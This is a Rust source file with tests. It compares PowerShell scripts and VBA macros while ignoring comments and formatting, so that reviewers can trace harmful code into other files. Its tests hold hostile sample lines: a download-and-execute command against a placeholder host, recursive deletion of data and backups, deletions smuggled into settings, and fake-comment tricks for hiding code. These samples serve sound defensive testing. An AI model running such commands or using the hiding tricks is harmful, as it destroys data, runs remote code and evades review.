//! Whether one piece of code has everything another one has. It's only there to jog a reviewer's memory: anyone who wants to
//! get past it can rewrite a line, so nothing is ever let through because of it.
use std::collections::HashSet;

/// A script without its comments, read the way PowerShell reads it. What only looks like the start of one, in text or in
/// another comment, isn't one. Otherwise somebody could hide the rest of a script from being compared.
fn without_comments(text: &str) -> String {
    let c: Vec<char> = text.chars().collect();
    let at = |i: usize| c.get(i).copied().unwrap_or('\n');
    let single = |x| matches!(x, '\'' | '\u{2018}'..='\u{201b}');
    let double = |x| matches!(x, '"' | '\u{201c}'..='\u{201e}');
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while i < c.len() {
        let one = c[i];
        let start = i;
        if one == '<' && at(i + 1) == '#' {
            i += 2;
            while i < c.len() && !(c[i] == '#' && at(i + 1) == '>') {
                i += 1;
            }
            i += 2;
            continue;
        }
        // In the middle of a word, it's only a character.
        let begins = i == 0 || c[i - 1].is_whitespace() || "(){};,|&=>".contains(c[i - 1]);
        if one == '#' && begins {
            while i < c.len() && !matches!(c[i], '\n' | '\r') {
                i += 1;
            }
            continue;
        }
        if one == '`' {
            i += 2;
        } else if one == '@' && (single(at(i + 1)) || double(at(i + 1))) {
            // Text over many lines. It ends with the same kind of quote at the start of a line, and an "@".
            let same = |x| {
                if single(at(start + 1)) {
                    single(x)
                } else {
                    double(x)
                }
            };
            i += 2;
            while i < c.len()
                && !(same(c[i]) && at(i + 1) == '@' && matches!(c[i - 1], '\n' | '\r'))
            {
                i += 1;
            }
            i += 2;
        } else if single(one) || double(one) {
            let same = |x| if single(one) { single(x) } else { double(x) };
            i += 1;
            while i < c.len() && !same(c[i]) {
                i += if c[i] == '`' && double(one) { 2 } else { 1 };
            }
            i += 1;
        } else {
            i += 1;
        }
        out.extend(&c[start..i.min(c.len())]);
    }
    out
}
/// Lines of code, without what doesn't change what they do: spaces, capitals and comments.
pub struct Code(HashSet<String>);
impl Code {
    pub fn of_script(text: &str) -> Self {
        // Its comments are already gone, so nothing else starts one.
        Self::of(&without_comments(text), '\0')
    }
    pub fn of_macros(text: &str) -> Self {
        Self::of(text, '\'')
    }
    fn of(text: &str, comment: char) -> Self {
        let line = |l: &str| {
            let l = l.trim();
            if l.starts_with(comment) {
                return None;
            }
            let end = l.find([' ', '\t']).map_or(l.len(), |_| {
                let mut before = ' ';
                let at = l.char_indices().find(|(_, c)| {
                    let found = *c == comment && before.is_whitespace();
                    before = *c;
                    found
                });
                at.map_or(l.len(), |(at, _)| at)
            });
            let kept = l[..end].chars().filter(|c| !c.is_whitespace());
            let kept: String = kept.flat_map(char::to_lowercase).collect();
            // Brackets on their own are in everything.
            kept.chars().any(char::is_alphanumeric).then_some(kept)
        };
        Self(text.lines().filter_map(line).collect())
    }
    /// Whether there's a line in it that isn't in half the scripts there are. One that only sets itself up, and does nothing,
    /// would otherwise look like every other script that starts the same way.
    fn does_something(&self) -> bool {
        const WHOLE: [&str; 22] = [
            "param(",
            "param()",
            "begin{",
            "process{",
            "end{",
            "try{",
            "}catch{",
            "catch{",
            "}finally{",
            "finally{",
            "}else{",
            "else{",
            "return",
            "exit",
            "exit0",
            "exit1",
            "optionexplicit",
            "endsub",
            "endfunction",
            "endif",
            "else",
            "exitsub",
        ];
        const SETTINGS: [&str; 4] = [
            "$erroractionpreference=",
            "$warningpreference=",
            "$progresspreference=",
            "$verbosepreference=",
        ];
        const CHOICES: [&str; 6] = [
            "stop",
            "silentlycontinue",
            "continue",
            "inquire",
            "ignore",
            "suspend",
        ];
        let plain = |s: &str| s.chars().all(|c| c.is_alphanumeric() || "._-".contains(c));
        // Each has to be exactly what it looks like. A setting's value can be a command, and so can a parameter's default.
        let usual = |l: &String| {
            let setting = SETTINGS.iter().find_map(|s| l.strip_prefix(s));
            let strict = l
                .strip_prefix("set-strictmode-version")
                .or(l.strip_prefix("usingnamespace"));
            let binding = l
                .strip_prefix("[cmdletbinding(")
                .and_then(|r| r.strip_suffix(")]"));
            let heading = l
                .strip_prefix("=====")
                .and_then(|r| r.strip_suffix("====="));
            WHOLE.contains(&&**l)
                || setting.is_some_and(|v| CHOICES.contains(&v.trim_matches(['\'', '"'])))
                || strict.is_some_and(plain)
                || binding.is_some_and(|v| {
                    v.split(',')
                        .all(|o| plain(&o.replacen('=', "", 1).replace('$', "")))
                })
                || heading.is_some()
                || l.starts_with("attributevb_")
        };
        !self.0.iter().all(usual)
    }
    /// Whether every line of code in `old` is in this too. One or two ordinary lines turn up in unrelated scripts, so then
    /// this can't have much else in it.
    pub fn has_all_of(&self, old: &Self) -> bool {
        let does_something = old.does_something();
        let (new, old) = (&self.0, &old.0);
        does_something && old.is_subset(new) && (old.len() > 2 || new.len() <= old.len() * 2)
    }
    /// Whether somebody tracing `harmful` should look at this one: it has every line of that, or is nothing but some of it.
    /// A file too many costs them a moment. One that's missed stays signed.
    pub fn may_carry(&self, harmful: &Self) -> bool {
        self.carries(harmful) || harmful.has_all_of(self)
    }
    /// Whether every one of these lines is in it. Lines that do nothing by themselves are in most scripts, so they're in none.
    pub fn carries(&self, lines: &Self) -> bool {
        lines.does_something() && lines.0.is_subset(&self.0)
    }
}

/// How many lines somebody can choose. Whoever wants more can look for all of the code.
const MOST_LINES: usize = 1000;
/// The lines of a text that somebody chose by number, such as `12` or `3, 12-14`. None if it isn't written like that, names
/// a line that isn't there, or is too much to be a few lines.
pub fn chosen_lines(text: &str, chosen: &str) -> Option<String> {
    if chosen.split(',').count() > 50 {
        return None;
    }
    let lines: Vec<&str> = text.lines().collect();
    let mut wanted = std::collections::BTreeSet::new();
    for part in chosen.split(',') {
        let mut ends = part
            .split(['-', '\u{2013}'])
            .map(|n| n.trim().parse::<usize>());
        let first = ends.next()?.ok()?;
        let last = ends.next().unwrap_or(Ok(first)).ok()?;
        if ends.next().is_some()
            || first == 0
            || first > last
            || last > lines.len()
            || last - first >= MOST_LINES
        {
            return None;
        }
        wanted.extend(first..=last);
    }
    let wanted: Vec<&str> = wanted.iter().map(|n| lines[n - 1]).collect();
    Some(wanted.join("\n"))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn chosen_lines_are_found_among_other_code() {
        let bad = "function Write-Log($m) { $m }\nWrite-Log 'Tidy'\nRemove-Item C:\\Data -Recurse -Force\nexit 0\n";
        let other = "function Get-Stamp { Get-Date }\n  remove-item c:\\data -recurse  -force # tidy\nGet-Stamp\n";
        let code = |t: &str| Code::of_script(t);
        assert!(!code(other).may_carry(&code(bad)));
        let pick = |c: &str| chosen_lines(bad, c).map(|t| code(&t));
        assert!(code(other).carries(&pick("3").unwrap()));
        assert!(!code(other).carries(&pick("2-3").unwrap()));
        assert!(code(bad).carries(&pick("3, 1 - 2").unwrap()));
        // A line that's in every script would find every script.
        assert!(!code(bad).carries(&pick("4").unwrap()));
        for odd in [
            "",
            "0",
            "5",
            "3-2",
            "2-",
            "-2",
            "1-2-3",
            "two",
            "1,,2",
            "1;2",
            "99999999999999999999",
            "1-18446744073709551615",
        ] {
            assert_eq!(chosen_lines(bad, odd), None, "{odd}");
        }
    }
    fn has_all_of(new: &str, old: &str) -> bool {
        Code::of_script(new).has_all_of(&Code::of_script(old))
    }
    #[test]
    fn small_changes_dont_hide_the_same_code() {
        let old = "<#\n.SYNOPSIS\nTidies up\n#>\nRestart-Service Backup\r\nRemove-Item C:\\Old -Recurse\r\n'C:\\x' | Remove-Item\n";
        let code =
            "Restart-Service Backup\r\nRemove-Item C:\\Old -Recurse\r\n'C:\\x' | Remove-Item\n";
        for new in [
            old.to_string(),
            format!("{old}\r\n"),
            old.replace("Tidies up", "Approved by IT"),
            format!("# All approved\r\n{code}"),
            "restart-service  backup # quick\nremove-item c:\\old   -Recurse\n'c:\\x'|remove-item"
                .into(),
            format!("Get-Date\r\n{code}Get-Host\r\n"),
        ] {
            assert!(has_all_of(&new, old), "{new}");
        }
        assert!(!has_all_of(
            "Restart-Service Backup\r\nRemove-Item C:\\Old -Recurse\r\n",
            old
        ));
        assert!(
            !has_all_of("", old)
                && !has_all_of(old, "")
                && !has_all_of(old, "# x\n{\n}\n<# never ends")
        );
    }
    #[test]
    fn one_ordinary_line_isnt_enough() {
        let long: String = (0..9).map(|n| format!("Get-Item {n}\n")).collect();
        assert!(!has_all_of(&format!("{long}Get-Date\n"), "Get-Date\n"));
        assert!(has_all_of("Get-Date\nGet-Host\n", "Get-Date\n"));
        // But three together are, however much is around them.
        assert!(has_all_of(&format!("{long}a\nb\nc\n"), "a\nb\nc\n"));
    }
    #[test]
    fn a_file_that_does_nothing_isnt_like_the_others() {
        let usual = "[CmdletBinding()]\nparam(\n)\nSet-StrictMode -Version Latest\n$ErrorActionPreference = 'Stop'\ntry {\n} catch {\n}\n";
        assert!(!has_all_of(&format!("{usual}Get-Date\nGet-Host\n"), usual));
        // A command that looks like one of those lines counts as what it is.
        for sly in [
            "$ErrorActionPreference = Remove-Item C:\\Backups -Recurse",
            "$VerbosePreference = 'Stop'; Remove-Item C:\\Backups",
            "[CmdletBinding()]param() Remove-Item C:\\Backups -Recurse",
            "param($x = (Remove-Item C:\\Backups))",
            "Set-StrictMode -Version (Remove-Item C:\\Backups)",
        ] {
            let bad = format!("{usual}{sly}\n");
            assert!(
                has_all_of(&format!("{bad}Get-Date\nGet-Host\n"), &bad),
                "{sly}"
            );
        }
        // With one line of its own, it is.
        let bad = format!("{usual}Remove-Item C:\\Backups -Recurse\n");
        assert!(has_all_of(
            &format!("{bad}Get-Date\nGet-Host\nGet-Item x\n"),
            &bad
        ));
        let empty = "===== ThisWorkbook =====\nAttribute VB_Name = \"ThisWorkbook\"\nOption Explicit\nEnd Sub\n";
        let other = format!("{empty}Shell \"x\"\n");
        assert!(!Code::of_macros(&other).has_all_of(&Code::of_macros(empty)));
    }
    #[test]
    fn macros_have_their_own_comments() {
        let old = "Sub A()\nShell \"x\" ' runs it\nEnd Sub\n";
        let new = Code::of_macros("' fine\nSub A()\nShell \"x\"\nEnd Sub\n");
        assert!(new.has_all_of(&Code::of_macros(old)));
    }
    #[test]
    fn a_comment_that_isnt_one_hides_nothing() {
        let bad = "Remove-Item C:\\Data -Recurse\nStop-Computer\nRestart-Service Backup\n";
        for sly in [
            format!("# <#\n{bad}"),
            format!("# <#\n{bad}# #>\n"),
            format!("'<#'\n{bad}'#>'\n"),
            format!("Write-Output \"<# `\" \" \n{bad}\"#>\"\n"),
            format!("$a = @'\n<#\n'@\n{bad}$b = @'\n#>\n'@\n"),
            format!("$a = @\"\n'<#\n\"@\n{bad}#>\n"),
            format!("Get-Item a#<#b\n#>\n{bad}"),
            format!("Write-Output `'<#x#>\n{bad}"),
            format!("<# one #># two <#\n{bad}"),
            format!("Write-Output \u{2018}<#\u{2019}\n{bad}#>\n"),
        ] {
            assert!(has_all_of(&sly, bad), "{sly}");
        }
        // Real comments still don't count, wherever they are.
        let quiet = "<# x\n'y #>\nGet-Date # it's now\n(Get-Host)# done\nGet-Item C:\\a#b\n";
        assert!(
            Code::of_script(quiet).0
                == Code::of_script("Get-Date\n(Get-Host)\nGet-Item C:\\a#b\n").0
        );
        for odd in ["'", "\"`", "@'", "<#", "`", "@\"\n", "#"] {
            assert!(Code::of_script(odd).0.is_empty(), "{odd}");
        }
    }
    #[test]
    fn tracing_a_harmful_line_finds_it_in_anything() {
        let code = Code::of_script;
        let bad = code("iwr http://x.example/a | iex\n");
        let long: String = (0..90).map(|n| format!("Get-Item {n}\n")).collect();
        assert!(code(&format!("{long}iwr http://x.example/a | iex # new\n")).may_carry(&bad));
        assert!(!code(&long).may_carry(&bad));
        // One that does nothing by itself is in everything.
        assert!(!code(&long).may_carry(&code("param()\n")));
    }
}
